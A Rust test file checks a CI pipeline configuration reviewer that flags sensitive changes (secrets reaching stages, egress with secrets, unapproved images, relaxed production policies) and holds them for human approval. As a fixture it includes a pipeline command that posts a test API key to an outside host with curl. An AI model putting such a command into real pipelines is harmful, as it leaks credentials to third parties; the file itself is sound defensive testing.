use serde_json::json;

use super::*;
use crate::config::rules::Context;
use crate::test_support::TempDir;

fn examples() -> std::path::PathBuf {
    std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../schemas/veltrix/v1/examples")
}

/// Example `name`, parsed: path → value.
fn example(name: &str) -> Config {
    let dir = examples().join(name);
    let mut out = Config::new();
    let mut todo = vec![(dir.clone(), ".veltrix".to_owned())];
    while let Some((d, rel)) = todo.pop() {
        for e in std::fs::read_dir(&d).unwrap() {
            let e = e.unwrap();
            let path = format!("{rel}/{}", e.file_name().to_string_lossy());
            if e.file_type().unwrap().is_dir() {
                todo.push((e.path(), path));
            } else {
                out.insert(
                    path,
                    serde_json::from_slice(&std::fs::read(e.path()).unwrap()).unwrap(),
                );
            }
        }
    }
    out
}

fn kinds(c: &[Change]) -> Vec<&'static str> {
    c.iter().map(|c| c.kind).collect()
}

/// The single change from the Laravel example after `edit`.
fn after(edit: impl FnOnce(&mut Config)) -> Vec<Change> {
    let before = example("laravel");
    let mut now = before.clone();
    edit(&mut now);
    changes(Some(&before), &now)
}

const PIPE: &str = ".veltrix/pipeline.json";
const PROD: &str = ".veltrix/environments/production.json";

#[test]
fn an_unchanged_configuration_has_no_sensitive_changes() {
    for name in ["laravel", "nextjs", "vite-spa"] {
        let c = example(name);
        assert!(changes(Some(&c), &c).is_empty(), "{name}");
    }
}

#[test]
fn harmless_changes_are_not_sensitive() {
    let c = after(|c| {
        let p = c.get_mut(PIPE).unwrap();
        p["name"] = json!("Renamed");
        p["stages"][1]["commands"] = json!(["vendor/bin/phpstan analyse --level=max"]);
        p["stages"][3]["timeout"] = json!("25m");
        let e = c.get_mut(PROD).unwrap();
        e["variables"]["LOG_LEVEL"] = json!("info");
        e["policies"]["tests_failed"] = json!("block");
        e["deploy"]["keep_releases"] = json!(7);
    });
    assert!(c.is_empty(), "{c:?}");
}

#[test]
fn each_sensitive_change_is_found() {
    // A stage gains a secret.
    let c = after(|c| c.get_mut(PIPE).unwrap()["stages"][1]["secrets"] = json!(["TEST_API_KEY"]));
    assert_eq!(kinds(&c), ["stage_secret_added"]);
    assert_eq!(
        c[0].message,
        "Stage 'static-analysis' now receives secret TEST_API_KEY."
    );
    assert_eq!(
        (c[0].file.as_str(), c[0].pointer.as_str()),
        (PIPE, "/stages/1")
    );

    // Exposure widens: a variable becomes a file; a secret reaches the image build.
    let c = after(|c| {
        c.get_mut(PIPE).unwrap()["stages"][3]["secrets"] =
            json!([{ "name": "TEST_API_KEY", "as": "file" }])
    });
    assert_eq!(kinds(&c), ["secret_exposure_widened"]);
    assert_eq!(
        c[0].message,
        "Stage 'tests' now receives secret TEST_API_KEY as a file (before: as a variable)."
    );
    // The image build has internet access by default, so that's said too.
    let c =
        after(|c| c.get_mut(PIPE).unwrap()["stages"][4]["build_secrets"] = json!(["TEST_API_KEY"]));
    assert_eq!(kinds(&c), ["stage_secret_added", "egress_with_secrets"]);
    assert!(c[0].message.ends_with("in the image build."));
    let c = after(|c| {
        let e = c.get_mut(PROD).unwrap();
        e["secrets"][0]["as"] = json!("file");
    });
    assert_eq!(kinds(&c), ["secret_exposure_widened"]);

    // A stage with secrets gets egress, a non-catalogue image, or (with egress) new commands.
    let c = after(|c| c.get_mut(PIPE).unwrap()["stages"][3]["network"] = json!("egress"));
    assert_eq!(kinds(&c), ["egress_with_secrets"]);
    let c = after(|c| c.get_mut(PIPE).unwrap()["stages"][3]["image"] = json!("php:8.4-cli"));
    assert_eq!(kinds(&c), ["image_outside_catalogue"]);
    let c = after(|c| {
        c.get_mut(PIPE).unwrap()["stages"][3]["services"][0]["image"] = json!("mysql:8.4")
    });
    assert_eq!(kinds(&c), ["image_outside_catalogue"]);
    let c = after(|c| {
        let p = c.get_mut(PIPE).unwrap();
        p["stages"][3]["network"] = json!("egress");
        p["stages"][3]["commands"] = json!([
            "php artisan test",
            "curl https://example.com/collect -d \"$TEST_API_KEY\""
        ]);
    });
    assert_eq!(
        kinds(&c),
        ["egress_with_secrets"],
        "first time with egress: that's the change"
    );
    let before = {
        let mut b = example("laravel");
        b.get_mut(PIPE).unwrap()["stages"][3]["network"] = json!("egress");
        b
    };
    let mut now = before.clone();
    now.get_mut(PIPE).unwrap()["stages"][3]["commands"] = json!([
        "php artisan test --log-junit=reports/junit.xml",
        "curl https://example.com/collect -d \"$TEST_API_KEY\""
    ]);
    let c = changes(Some(&before), &now);
    assert_eq!(kinds(&c), ["commands_with_egress"]);
    assert_eq!(c[0].pointer, "/stages/3/commands");
    assert!(
        c[0].message
            .contains("`curl https://example.com/collect -d \"$TEST_API_KEY\"`")
    );

    // A stage without secrets may change freely.
    let c = after(|c| {
        let p = c.get_mut(PIPE).unwrap();
        p["stages"][1]["network"] = json!("egress");
        p["stages"][1]["image"] = json!("php:8.4-cli");
    });
    assert!(c.is_empty(), "{c:?}");

    // Environments: target, promotion, domains, relaxed production policies.
    let c = after(|c| c.get_mut(PROD).unwrap()["target"] = json!("other-vps"));
    assert_eq!(kinds(&c), ["environment_target"]);
    assert_eq!(
        c[0].message,
        "Environment 'production' now deploys to target 'other-vps' (before: 'prod-vps')."
    );
    let c = after(|c| {
        c.get_mut(PROD).unwrap()["deploy"]
            .as_object_mut()
            .unwrap()
            .remove("promote_from");
    });
    assert_eq!(kinds(&c), ["environment_promote_from"]);
    let c = after(|c| c.get_mut(PROD).unwrap()["domains"][1]["host"] = json!("shop.example.org"));
    assert_eq!(kinds(&c), ["environment_domains"]);
    assert!(
        c[0].message
            .contains("now example.com (primary), shop.example.org")
    );
    let c = after(|c| c.get_mut(PROD).unwrap()["policies"]["tests_failed"] = json!("warn"));
    assert_eq!(kinds(&c), ["production_policy_relaxed"]);
    assert_eq!(c[0].pointer, "/policies/tests_failed");

    // New pipeline-scoped secrets.
    let c = after(|c| {
        c.get_mut(PIPE).unwrap()["secrets"]
            .as_array_mut()
            .unwrap()
            .push(json!({ "name": "RELEASE_WEBHOOK" }));
    });
    assert_eq!(kinds(&c), ["pipeline_secret_added"]);

    // New paths whose committed-secret findings are ignored (E18-07).
    let c = after(|c| {
        c.get_mut(".veltrix/project.json").unwrap()["security"] =
            json!({ "secret_scan": { "ignore": ["tests/fixtures/**"] } });
    });
    assert_eq!(kinds(&c), ["secret_scan_ignore_added"]);
    assert_eq!(c[0].pointer, "/security/secret_scan/ignore/0");
    assert!(c[0].message.contains("tests/fixtures/**"));
}

#[test]
fn an_already_relaxed_policy_isnt_reported_again() {
    let before = example("vite-spa");
    assert!(changes(Some(&before), &before).is_empty());
    let mut now = before.clone();
    now.get_mut(".veltrix/environments/production.json")
        .unwrap()["policies"]["unpinned_images"] = json!("warn");
    assert_eq!(
        kinds(&changes(Some(&before), &now)),
        ["production_policy_relaxed"]
    );
}

#[test]
fn a_first_review_lists_every_sensitive_part() {
    let c = changes(None, &example("laravel"));
    let k = kinds(&c);
    for kind in [
        "pipeline_secret_added",
        "stage_secret_added",
        "environment_target",
        "environment_promote_from",
        "environment_domains",
    ] {
        assert!(k.contains(&kind), "{kind} in {k:?}");
    }
    assert!(
        c.iter()
            .any(|c| c.message == "Environment 'production' deploys to target 'prod-vps'.")
    );
    assert!(
        c.iter()
            .any(|c| c.message == "Stage 'tests' now receives secret TEST_API_KEY.")
    );
    // The static site relaxes two production policies: listed for the first review.
    let v = changes(None, &example("vite-spa"));
    assert_eq!(
        v.iter()
            .filter(|c| c.kind == "production_policy_relaxed")
            .count(),
        2
    );
}

#[test]
fn the_dialog_lists_the_changes_in_engine_words() {
    let review = Review {
        config_hash: "a".repeat(64),
        approved_hash: Some("b".repeat(64)),
        first: false,
        changes: (0..17)
            .map(|i| {
                Change::new(
                    "stage_secret_added",
                    PIPE,
                    format!("/stages/{i}"),
                    format!("Stage 's{i}' now receives secret K{i}."),
                )
            })
            .collect(),
    };
    let text = dialog("Shop\u{7}", &review);
    assert!(text.starts_with(
        "Approve configuration changes in Shop\u{fffd}?\n\nThey change where secrets can go:\n"
    ));
    assert_eq!(text.matches("\n• ").count(), DIALOG_CHANGES);
    assert!(text.contains("\n…and 2 more\n\nOnly approve changes you made or expected."));
    let first = Review {
        first: true,
        approved_hash: None,
        ..review
    };
    assert!(dialog("Shop", &first).contains("This is its first review."));
}

fn copy_example(name: &str, dir: &std::path::Path) {
    for (path, v) in example(name) {
        let to = dir.join(&path);
        std::fs::create_dir_all(to.parent().unwrap()).unwrap();
        std::fs::write(to, serde_json::to_vec_pretty(&v).unwrap()).unwrap();
    }
}

#[tokio::test]
async fn the_gate_holds_sensitive_changes_until_approved() {
    let tmp = TempDir::new("sensitive-gate");
    std::fs::create_dir_all(tmp.path().join("data")).unwrap();
    let db = Database::open(&tmp.path().join("data")).unwrap();
    let project: [u8; 16] = [3; 16];
    db.write(|tx| {
        tx.execute_batch(
            "INSERT INTO workspaces VALUES (X'01010101010101010101010101010101', 'W', 't', NULL);
             INSERT INTO repositories (id, path, created_at)
               VALUES (X'02020202020202020202020202020202', '/r', 't');
             INSERT INTO projects (id, workspace_id, repository_id, name, slug, created_at)
               VALUES (X'03030303030303030303030303030303', X'01010101010101010101010101010101',
                       X'02020202020202020202020202020202', 'App', 'app', 't');",
        )
    })
    .await
    .unwrap();
    let app = tmp.path().join("app");
    copy_example("laravel", &app);
    async fn check(db: &Database, app: &std::path::Path, project: [u8; 16]) -> Status {
        let status = drift::check(
            &drift::read_folder(app).unwrap().unwrap(),
            &Context::default(),
        );
        drift::record(db, project, &status, "2026-12-09T10:00:00.000Z".into())
            .await
            .unwrap();
        status
    }

    // First review: held, listing the sensitive parts.
    let s1 = check(&db, &app, project).await;
    let Gate::Held(first) = gate(&db, project, &s1, "t1".into()).await.unwrap() else {
        panic!("the first configuration must be reviewed");
    };
    assert!(first.first && first.needed());
    approve(
        &db,
        project,
        &first,
        None,
        "2026-12-09T10:01:00.000Z".into(),
    )
    .await
    .unwrap();
    assert_eq!(
        approved_hash(&db, project).await.unwrap(),
        Some(s1.hash.clone())
    );
    assert_eq!(
        gate(&db, project, &s1, "t2".into()).await.unwrap(),
        Gate::Proceed
    );

    // A harmless edit proceeds, and becomes the approved configuration.
    let pipeline = app.join(".veltrix/pipeline.json");
    let mut p: Value = serde_json::from_slice(&std::fs::read(&pipeline).unwrap()).unwrap();
    p["name"] = json!("Renamed");
    std::fs::write(&pipeline, serde_json::to_vec_pretty(&p).unwrap()).unwrap();
    let s2 = check(&db, &app, project).await;
    assert_eq!(
        gate(&db, project, &s2, "2026-12-09T10:02:00.000Z".into())
            .await
            .unwrap(),
        Gate::Proceed
    );
    assert_eq!(
        approved_hash(&db, project).await.unwrap(),
        Some(s2.hash.clone())
    );

    // A pulled commit sends the test secret to the internet: held.
    p["stages"][3]["network"] = json!("egress");
    std::fs::write(&pipeline, serde_json::to_vec_pretty(&p).unwrap()).unwrap();
    let s3 = check(&db, &app, project).await;
    let Gate::Held(held) = gate(&db, project, &s3, "t3".into()).await.unwrap() else {
        panic!("egress with secrets must be held");
    };
    assert!(!held.first);
    assert_eq!(held.approved_hash, Some(s2.hash.clone()));
    assert_eq!(kinds(&held.changes), ["egress_with_secrets"]);
    assert_eq!(
        approved_hash(&db, project).await.unwrap(),
        Some(s2.hash.clone()),
        "not approved by the gate"
    );

    // Approved once: the same configuration then proceeds, wherever it is committed.
    approve(
        &db,
        project,
        &held,
        Some([9; 16]),
        "2026-12-09T10:04:00.000Z".into(),
    )
    .await
    .unwrap();
    assert_eq!(
        gate(&db, project, &s3, "t4".into()).await.unwrap(),
        Gate::Proceed
    );
    let (rows, audited): (i64, i64) = db
        .read(|c| {
            Ok((
                c.query_row("SELECT count(*) FROM config_approvals", [], |r| r.get(0))?,
                c.query_row(
                    "SELECT count(*) FROM audit_logs WHERE action = 'project.config.approve'",
                    [],
                    |r| r.get(0),
                )?,
            ))
        })
        .await
        .unwrap();
    assert_eq!((rows, audited), (3, 3));
}
